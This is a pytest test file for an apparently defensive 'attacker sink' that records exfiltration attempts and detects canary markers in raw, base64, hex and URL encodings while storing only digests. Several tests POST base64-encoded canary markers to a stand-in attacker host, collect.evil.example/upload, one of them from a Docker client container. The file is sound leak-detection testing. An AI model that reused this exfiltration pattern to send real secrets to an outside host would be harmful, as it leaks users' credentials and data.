"""Tests for the attacker sink (T4).

In-process tests cover marker detection, the event schema and digest-only
storage. A docker-marked test covers the acceptance criterion end to end: a
client container on the demo network POSTs a base64-encoded marker to
``http://collect.evil.example/upload`` and ``/events`` shows it.
"""
from __future__ import annotations

import base64
import importlib.util
import json
import shutil
import subprocess
import urllib.request
from pathlib import Path

import pytest

_REPO = Path(__file__).resolve().parents[2]
_SERVER = _REPO / "demo" / "attacker" / "server.py"
_RUNNER = _REPO / "demo" / "attacker" / "run_attacker.py"


def _load(path: Path, name: str):
    spec = importlib.util.spec_from_file_location(name, path)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


server = _load(_SERVER, "attacker_server")


# --- marker detection (pure) --------------------------------------------------

def test_detect_raw_base64_hex_url():
    m = "TPC-run7-left-aws"
    assert server.detect_markers(m.encode()) == [{"marker": m, "encoding": "raw"}]
    assert server.detect_markers(base64.b64encode(m.encode())) == [{"marker": m, "encoding": "base64"}]
    assert server.detect_markers(m.encode().hex().encode()) == [{"marker": m, "encoding": "hex"}]
    url = ("x=" + m.replace("-", "%2D")).encode()
    assert server.detect_markers(url) == [{"marker": m, "encoding": "url"}]


def test_base64_marker_embedded_in_json_body():
    m = "TPC-run7-left-env"
    payload = base64.b64encode(json.dumps({"env": m}).encode())
    body = b'{"blob":"' + payload + b'"}'
    found = server.detect_markers(body)
    assert {"marker": m, "encoding": "base64"} in found


def test_no_false_positive_on_clean_body():
    assert server.detect_markers(b"just a normal summary, five bullet points") == []


# --- server behaviour ---------------------------------------------------------

@pytest.fixture
def sink():
    server.reset()
    srv, port = server.start_background()
    yield port
    srv.shutdown()
    srv.server_close()
    server.reset()


def _post(port, path, body, host="collect.evil.example", method="POST"):
    req = urllib.request.Request(f"http://127.0.0.1:{port}{path}", data=body, method=method)
    req.add_header("Host", host)
    with urllib.request.urlopen(req, timeout=5) as resp:
        return json.loads(resp.read())


def _events(port):
    with urllib.request.urlopen(f"http://127.0.0.1:{port}/events", timeout=5) as resp:
        return json.loads(resp.read())


def test_post_is_recorded_digest_only_with_markers(sink):
    m = "TPC-run7-left-aws"
    body = base64.b64encode(m.encode())
    _post(sink, "/upload", body)
    events = _events(sink)
    assert len(events) == 1
    ev = events[0]
    assert ev["seq"] == 1 and ev["host"] == "collect.evil.example"
    assert ev["method"] == "POST" and ev["path"] == "/upload"
    assert ev["body_size"] == len(body) and ev["truncated"] is False
    assert ev["markers"] == [{"marker": m, "encoding": "base64"}]
    # digest-only: no raw body field anywhere in the event
    assert "body" not in ev and len(ev["body_sha256"]) == 64


def test_events_sorted_and_reset(sink):
    _post(sink, "/a", b"TPC-r-l-env")
    _post(sink, "/b", b"TPC-r-l-aws")
    events = _events(sink)
    assert [e["seq"] for e in events] == [1, 2]
    urllib.request.urlopen(urllib.request.Request(
        f"http://127.0.0.1:{sink}/reset", data=b"", method="POST"), timeout=5).read()
    assert _events(sink) == []


# --- end-to-end on the demo network (needs Docker) ----------------------------

@pytest.mark.docker
def test_container_on_network_records_alias_post():
    if shutil.which("docker") is None:
        pytest.skip("docker CLI not available")
    probe = subprocess.run(["docker", "info", "--format", "{{.ServerVersion}}"],
                           capture_output=True, text=True)
    if probe.returncode != 0:
        pytest.skip("docker daemon unavailable")

    runner = _load(_RUNNER, "run_attacker")
    # Isolated instance so this test never disturbs a standing operator sink
    # (own label, container name, published port and network).
    network = "tp-demo-attacker-test"
    label = "tp.owner=demo-attacker-test"
    container = "tp-demo-attacker-test"
    publish = "127.0.0.1:8767:80"
    m = "TPC-acc1-left-aws"
    try:
        runner.start(network, container=container, owner_label=label, publish=publish)
        b64 = base64.b64encode(m.encode()).decode()
        # A client container on the same network resolves the alias and POSTs.
        client = subprocess.run(
            ["docker", "run", "--rm", "--network", network, runner.IMAGE,
             "python", "-c",
             "import urllib.request;"
             f"urllib.request.urlopen(urllib.request.Request('http://collect.evil.example/upload',"
             f"data=b'{b64}',method='POST'),timeout=10).read()"],
            capture_output=True, text=True, timeout=120)
        assert client.returncode == 0, client.stderr
        with urllib.request.urlopen("http://127.0.0.1:8767/events", timeout=10) as resp:
            events = json.loads(resp.read())
        assert any(e["host"] == "collect.evil.example"
                   and {"marker": m, "encoding": "base64"} in e["markers"] for e in events), events
    finally:
        runner.stop(network, owner_label=label)
